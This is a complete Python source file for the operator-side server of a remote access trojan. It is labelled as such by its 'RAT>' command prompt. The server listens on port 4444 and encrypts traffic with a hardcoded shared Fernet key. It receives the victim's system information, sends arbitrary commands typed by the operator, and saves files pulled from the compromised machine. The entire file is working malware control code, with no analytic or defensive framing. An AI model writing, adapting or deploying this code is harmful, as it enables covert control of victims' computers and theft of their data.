import socket
from cryptography.fernet import Fernet
import json
import os

# === Configuration ===
CONFIG = {
    'HOST': '0.0.0.0',
    'PORT': 4444,
    'BUFFER_SIZE': 4096,
    'ENCRYPTION_KEY': b'HCQhBzNRT2YlkwusAN9sh7zU97ejoRP8ucVksyTj7Uo='  # must match client
}


# === Crypto Handler ===
class CryptoHandler:
    def __init__(self, key):
        self.cipher = Fernet(key)

    def encrypt(self, data):
        if isinstance(data, str):
            data = data.encode()
        return self.cipher.encrypt(data)

    def decrypt(self, data):
        if isinstance(data, str):
            data = data.encode()
        return self.cipher.decrypt(data).decode(errors='ignore')


# === Main Server Loop ===
def run_server():
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as server:
        server.bind((CONFIG['HOST'], CONFIG['PORT']))
        server.listen(1)

        print(f"[*] Waiting for incoming connection on port {CONFIG['PORT']}...")
        client_socket, addr = server.accept()
        print(f"[+] Connected from {addr}")

        crypto = CryptoHandler(CONFIG['ENCRYPTION_KEY'])

        try:
            # Receive system info
            sysinfo_encrypted = client_socket.recv(CONFIG['BUFFER_SIZE'])
            sysinfo = crypto.decrypt(sysinfo_encrypted)
            try:
                sysinfo_data = json.loads(sysinfo)
                print("[System Info]")
                for k, v in sysinfo_data.items():
                    print(f"  {k}: {v}")
            except:
                print(f"[Raw Info] {sysinfo}")

            while True:
                cmd = input("RAT> ").strip()
                if not cmd:
                    continue

                encrypted_cmd = crypto.encrypt(cmd)
                client_socket.send(encrypted_cmd)

                if cmd == "exit":
                    print("[*] Disconnecting.")
                    break

                # === FILE HANDLING ===
                response = client_socket.recv(CONFIG['BUFFER_SIZE'])

                if response.startswith(b"FILE:"):
                    try:
                        header = response.decode()
                        _, filename, filesize = header.split(":", 2)
                        filesize = int(filesize)

                        print(f"[↓] Receiving file: {filename} ({filesize} bytes)")
                        with open(filename, "wb") as f:
                            received = 0
                            while received < filesize:
                                chunk = client_socket.recv(CONFIG['BUFFER_SIZE'])
                                if not chunk:
                                    break
                                f.write(chunk)
                                received += len(chunk)
                        print(f"[✓] File saved: {filename}")
                    except Exception as e:
                        print(f"[!] File receive error: {e}")
                    continue  # skip decryption after file transfer

                # === TEXT RESPONSE ===
                try:
                    decrypted = crypto.decrypt(response)
                    print(decrypted)
                except Exception as e:
                    print(f"[!] Error decrypting response: {e}")

        except Exception as e:
            print(f"[!] Connection error: {e}")
        finally:
            client_socket.close()
            print("[*] Connection closed.")


# === Start ===
if __name__ == "__main__":
    run_server()
